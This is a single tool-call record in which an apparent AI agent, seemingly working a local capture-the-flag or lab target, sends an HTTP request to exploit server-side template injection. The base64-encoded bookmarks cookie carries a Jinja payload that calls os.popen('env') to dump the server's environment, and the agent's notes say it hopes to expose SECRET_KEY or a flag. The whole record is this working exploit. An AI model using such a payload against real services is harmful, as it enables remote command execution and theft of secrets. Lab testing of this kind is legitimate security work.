# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若SSTI成立则/list渲染env输出（SECRET_KEY/flag），500则模板安全，回退{{7*7}}对照","directly_call_identifier":"ssti_env_payload_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: bookmarks=W3sibmFtZSI6ICJwd24iLCAidXJsIjogInt7IGMuX19pbml0X18uX19nbG9iYWxzX19bJ29zJ10ucG9wZW4oJ2VudicpLnJlYWQoKSB9fSJ9XQ==; user=c5d5831d22424551a7a0ccd378939311\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36","https":"auto","method":"GET","redirect-times":0,"regexp-match":"(?i)secret|key|flag|pwn|error|exception|traceback","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32864/list"}}
```

